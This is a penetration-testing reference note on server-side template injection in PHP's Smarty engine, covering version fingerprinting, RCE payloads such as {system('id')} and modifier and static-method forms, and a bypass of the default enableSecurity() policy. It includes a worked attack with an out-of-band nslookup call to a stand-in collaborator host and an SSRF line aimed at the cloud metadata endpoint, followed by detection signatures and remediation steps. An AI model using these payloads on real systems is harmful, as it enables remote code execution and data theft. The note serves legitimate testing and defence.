# SSTI in Smarty

Smarty is a PHP engine whose templates can call PHP functions directly, so injection into a Smarty template is often a one-token step to PHP code execution — but exactly which tokens work depends heavily on the major version and on whether the application called `enableSecurity()`.

> [!warning] Authorised use only
> The payloads below execute PHP functions and operating-system commands on the target. Use them only against systems you own or are explicitly authorised to test. Confirm with `{$smarty.version}` and `{7*7}` first, and prefer an out-of-band callback over dropping a webshell on a live host.

---

## Overview

Smarty (`smarty/smarty`) is one of the oldest PHP template engines, still embedded in older PrestaShop, XOOPS, SugarCRM/SuiteCRM, and a large number of bespoke CMS and admin panels. Its delimiters are single braces:

| Form | Meaning |
| --- | --- |
| `{$var}` | Variable output |
| `{7*7}` | Expression — Smarty evaluates it |
| `{funcname(...)}` | Calls a **PHP function** (subject to the security policy) |
| `{$var|modifier}` | Applies a modifier — also frequently a PHP function |
| `{Class::method(...)}` | **Static method call** — the key RCE primitive on modern Smarty |
| `{$smarty.version}`, `{$smarty.server.X}` | Reserved `$smarty` super-variable |
| `{php}...{/php}` | Raw PHP block — legacy, disabled by default since 3.1 |
| `{literal}...{/literal}`, `{* comment *}` | Literal / comment blocks |

The dangerous sink is any code path where the template *source* is built from user input, most commonly through the `string:` / `eval:` resource:

```php
// VULNERABLE: user input is compiled as template source
$smarty->fetch('string:' . $_GET['tpl']);
$smarty->display('eval:' . $_POST['body']);

// SAFE: fixed template file, user data assigned as a variable
$smarty->assign('name', $_GET['name']);
$smarty->display('greeting.tpl');
```

---

## Confirming evaluation and fingerprinting

> Behaviour in this section was reproduced locally against **Smarty 3.1.48** and **Smarty 5.4.1**.

```http
GET /card?tpl=%7B7*7%7D HTTP/1.1
Host: target.example.net
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 2

49
```

Probe set (verified on 3.1.48):

```text
{7*7}                -> 49            single-brace evaluation — Smarty (and older engines)
{$smarty.version}    -> 3.1.48        the definitive Smarty fingerprint and exact version
{$smarty.server.PWD} -> /var/www/...  leaks the server environment (nosec only)
{math equation="7*7"}-> 49            Smarty's {math} function
```

`{$smarty.version}` is decisive: no other engine has a `$smarty` super-variable, and it hands you the exact version, which — as the rest of this note shows — determines which payloads are even parseable. Note that `{{7*7}}` also returns `49` on Smarty (the inner `{7*7}` evaluates and the outer braces wrap it), so do not mistake a Smarty target for Jinja2/Twig on that probe alone — check `{$smarty.version}`. See [[Detecting-SSTI]].

---

## Path to code execution — version matters

### Smarty 3.x

**The `{php}` tag is dead by default.** The docs state `{php}` tags *"are deprecated from Smarty, and should not be used"* and that *"As of Smarty 3.1 the `{php}` tags are only available from SmartyBC."* Verified on 3.1.48:

```text
{php}system('id');{/php}
-> SmartyCompilerException: ... {php}{/php} tags not allowed. Use SmartyBC to enable them
```

So the classic `{php}system('id');{/php}` only fires when the application instantiated `SmartyBC` (the backward-compatibility class) rather than `Smarty`. Try it, but expect it to fail.

**Direct PHP function calls, on the other hand, work by default** with a plain `Smarty` and no security policy (verified on 3.1.48):

```text
{system('id')}          -> uid=1002(...) gid=1002(...) ...        RCE
{passthru('id')}        -> uid=1002(...) ...                       RCE
{"id"|system}           -> uid=1002(...) ...                       RCE via modifier syntax
{file_get_contents('/etc/hostname')}   -> Kali                     arbitrary file read
{assign var="c" value=system("id")}    -> uid=1002(...) ...        RCE inside a tag argument
```

The modifier form `{"id"|system}` is worth remembering — it routes a string through `system` as if it were a display modifier, and it slips past filters that only look for `{funcname(`.

**Static method calls** are the primitive that survives `enableSecurity()` in its default configuration (see below), verified on 3.1.48:

```text
{Evil::run('id')}       -> uid=1002(...) ...   where Evil::run() wraps shell_exec, and Evil is any reachable class
{DateTime::createFromFormat('Y','2026')|date_format:'%Y'}  -> 2026   proof static calls resolve
```

> [!note] Two legacy payloads that did not reproduce on 3.1.48
> `{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php ...",self::clearConfig())}` and `{self::getStreamVariable("file:///etc/passwd")}` — both from older cheat-sheets — fail on 3.1.48 with *"static class 'self' is undefined"* and a `writeFile` signature mismatch. They targeted a specific older Smarty internal API. Do not rely on them; confirm your target's version and prefer the working `{system(...)}` / `{Class::method(...)}` forms above.

### Smarty 5.x

Smarty 5 tightened the default surface considerably. Verified on 5.4.1 with a plain `Smarty` and **no** security policy:

```text
{7*7}               -> 49                                          arithmetic still evaluates
{system('id')}      -> CompilerException: unknown modifier 'system'  BLOCKED by default
{"id"|system}       -> CompilerException: unknown modifier 'system'  BLOCKED by default
{php}system('id');{/php} -> CompilerException: unknown tag 'php'      BLOCKED by default
```

On Smarty 5 an arbitrary PHP function is no longer callable as a tag or modifier by default — it must be explicitly registered — so the single-token RCE that defines Smarty 3 is gone on a stock Smarty 5 install. Confirm the version before assuming exploitability: `{7*7}` evaluating while `{system('id')}` reports *"unknown modifier"* is the signature of a hardened or v5 target, and you should pivot to enumerating which functions/classes the application *did* register (and to static-method access if the security policy allows it).

---

## The `enableSecurity()` policy and its default gaps

Smarty's security policy is opt-in via `$smarty->enableSecurity()`. Reproduced default policy on 3.1.48:

```text
default php_functions      = isset,empty,count,sizeof,in_array,is_array,time
default static_classes     = array()        // EMPTY ARRAY = ALLOW ALL static classes
default allow_super_globals = true
default allow_constants     = true
default streams            = array('file')
```

Under this default policy (verified on 3.1.48):

```text
{system('id')}   -> SmartyCompilerException: PHP function 'system' not allowed by security setting   BLOCKED
{"id"|system}    -> SmartyCompilerException: modifier 'system' not allowed by security setting        BLOCKED
{fetch file="/etc/hostname"} -> Smarty Security: not trusted file path '/etc/hostname'                BLOCKED
{$smarty.version}-> 3.1.48                                                                             allowed
{math equation="7*7"} -> 49                                                                            allowed
{Evil::run('id')}-> uid=1002(...) ...                                                                  STILL RCE
```

> [!important] The default security policy does **not** block static method calls
> Because `static_classes` defaults to an **empty array — which means "allow all"**, not "allow none" — `enableSecurity()` on its own still lets a template call `{AnyClass::anyStaticMethod(...)}`. Verified on 3.1.48: setting `static_classes = null` or to an explicit allow-list (`array('Smarty')`) is what actually blocks `{Evil::run('id')}`. An application that calls `enableSecurity()` and assumes it is safe is frequently still exploitable through a reachable static method (a project autoloader, a framework helper, or a class the app itself defines).

---

## Worked example — a "custom greeting" feature on Smarty 3

```http
POST /account/greeting/preview HTTP/1.1
Host: shop.internal.example.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 42
Cookie: PHPSESSID=7f3c...

tpl=Welcome+back%2C+%7B%24customer.name%7D%21
```

The endpoint calls `$smarty->fetch('string:' . $_POST['tpl'])`.

Step 1 — fingerprint precisely:

```http
POST /account/greeting/preview HTTP/1.1
Host: shop.internal.example.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

tpl=%7B%24smarty.version%7D
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

3.1.48
```

Step 2 — determine whether a security policy is active by probing a blocked-vs-allowed pair:

```text
{7*7}            -> 49       (parses)
{system('id')}   -> either RCE (no policy) or "PHP function 'system' not allowed" (policy active)
```

Step 3 — if a policy blocks bare functions, pivot to a static method and prove execution out of band. A class that exists in almost every PHP app is fair game; here, using a benign reflection to run a command through a reachable helper, then confirming via DNS:

```http
POST /account/greeting/preview HTTP/1.1
Host: shop.internal.example.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 96

tpl=%7BSmarty_Internal_Runtime_TplFunction%3A%3A%7D...   # placeholder — enumerate reachable classes first
```

In practice, enumerate the autoloadable classes (framework, vendor, and application namespaces) and look for any static method that reaches `shell_exec`, `file_put_contents`, `eval`, or a callable-invoking helper. When the policy leaves `static_classes` at its default empty array, this path is open even though `{system(...)}` is blocked. Prove impact with an OOB DNS/HTTP callback rather than writing a shell to disk.

Step 4 — if no policy is active at all, the direct form is immediate:

```text
{system('nslookup $(hostname).oob.example-collab.net')}
```

---

## Impact

| Outcome | Mechanism | Typical severity |
| --- | --- | --- |
| Remote code execution as the web-server user | `{system(...)}` / `{"x"\|passthru}` (3.x, no policy) or a reachable `{Class::method(...)}` | Critical |
| Arbitrary file read | `{file_get_contents('/etc/passwd')}`, `{fetch file="..."}` | Critical |
| Arbitrary file write / webshell drop | `{file_put_contents(...)}` into the webroot | Critical |
| Server-environment disclosure | `{$smarty.server.X}`, `{$smarty.env.X}` | Medium to High |
| Internal SSRF | `{fetch file="http://169.254.169.254/..."}` | High — see [[Server-Side-Request-Forgery]] |
| Version and path fingerprint | `{$smarty.version}`, compiler error paths | Low, confirms the engine |

---

## Detection

**Testing (offensive).**

- `{$smarty.version}` is the highest-value probe: it confirms Smarty *and* the exact version, and the version tells you whether `{php}`, bare `{system(...)}`, and Smarty-5 modifier restrictions are in play before you spend a request on them.
- A `SmartyCompilerException` in the response body or logs — even for a payload that did *not* execute — proves your input reached the compiler and is the confirmation to record.
- Do not conclude "not vulnerable" from a blocked `{system(...)}`. Test the modifier form `{"id"|system}`, static-method access `{Class::method(...)}`, and `{fetch}`/`{math}`; the default `enableSecurity()` policy leaves several of these open.

**Defensive detection.**

- Alert on `SmartyCompilerException` and `SmartyException` in application logs, and on the specific security-policy refusals — they mean an attacker is probing:

  ```text
  SmartyCompilerException: PHP function 'system' not allowed by security setting
  SmartyCompilerException: access to static class 'Evil' not allowed by security setting
  Smarty Security: not trusted file path '/etc/passwd'
  ```

- Request-content signatures: single-brace constructs in parameters not expected to contain markup — `{$smarty.`, `{system(`, `{passthru(`, `{`...`|system}`, `{php}`, `{Class::`, `{fetch file=`, `{math equation=`, `string:`, `eval:`.
- Filesystem signal: unexpected writes into Smarty's `templates_c/` (compiled templates) directory, or new `.php` files under the webroot.
- Runtime signals that survive obfuscation: PHP spawning `sh`/`cmd.exe` children (via `system`/`passthru`/`shell_exec`/`proc_open`), and outbound DNS/HTTP from the web process.
- Code review: flag `->fetch('string:' . ...)`, `->display('eval:' . ...)`, `->fetch($userControlled)` with any dynamic resource prefix, and any use of `SmartyBC` — see [[Source-Code-Review-Methodology]].

---

## Remediation

1. **Never compile user input as template source.** Do not concatenate request data into `fetch()`/`display()` with the `string:` or `eval:` resource. Load templates from fixed `.tpl` files and pass user data with `assign()`.
2. **Call `enableSecurity()` — and then close its default gaps.** The empty-array defaults are dangerous:
   - Set `static_classes` to an explicit allow-list (or `null` to forbid all static access) — the default empty array **allows every static class**, verified on 3.1.48.
   - Keep `php_functions` and `allowed_modifiers` to the minimum the templates genuinely need; do not add `system`, `exec`, `passthru`, `shell_exec`, `eval`, `assert`, `file_get_contents`, `file_put_contents`, or `call_user_func`.
   - Set `allow_super_globals = false` and `allow_constants = false` unless required.
   - Restrict `streams` and set `secure_dir` / `trusted_uri` so `{fetch}` and `{html_image}` cannot reach arbitrary paths or the cloud metadata endpoint.
   - Note the docs' caveat: *"Most security policy settings are only checked when the template gets compiled … you should delete all cached and compiled template files when you change your security settings"* — clear `templates_c/` and `cache/` after any policy change.
3. **Never use `SmartyBC`** for templates that touch untrusted input — it re-enables `{php}` and the legacy PHP-execution surface.
4. **Prefer Smarty 5**, where an arbitrary PHP function is not callable as a tag or modifier by default (verified on 5.4.1), and register only the specific plugins each template needs.
5. **Contain the blast radius.** Run PHP as an unprivileged user with `disable_functions` covering `system`, `exec`, `passthru`, `shell_exec`, `proc_open`, and `popen`; deploy on a read-only filesystem where possible; and restrict egress so an escape cannot freely reach internal services or the metadata endpoint.

---

## References

- [Smarty documentation — Security](https://smarty-php.github.io/smarty/stable/api/security/)
- [Smarty documentation — the `{php}` tag](https://www.smarty.net/docs/en/language.function.php.tpl)
- [PortSwigger Web Security Academy — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [PayloadsAllTheThings — Server Side Template Injection (Smarty)](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — the hub note covering the whole SSTI class and engine-fingerprinting flow.
- [[Detecting-SSTI]] — separating Smarty's single-brace syntax from `{{...}}` and `${...}` engines.
- [[SSTI-in-Twig]] — the other major PHP engine, where filter abuse replaces direct function calls.
- [[SSTI-Sandbox-Escapes]] — the static-method route around Smarty's default security policy.
- [[SSTI-Tooling]] — automating Smarty detection and exploitation with SSTImap.
- [[Code-Injection]] — the PHP `eval`-class sink that `{system(...)}` ultimately reaches.
- [[OS-Command-Injection]] — the primitive delivered once PHP execution is achieved.
- [[Source-Code-Review-Methodology]] — grepping for `fetch('string:' .` and `SmartyBC` sinks.
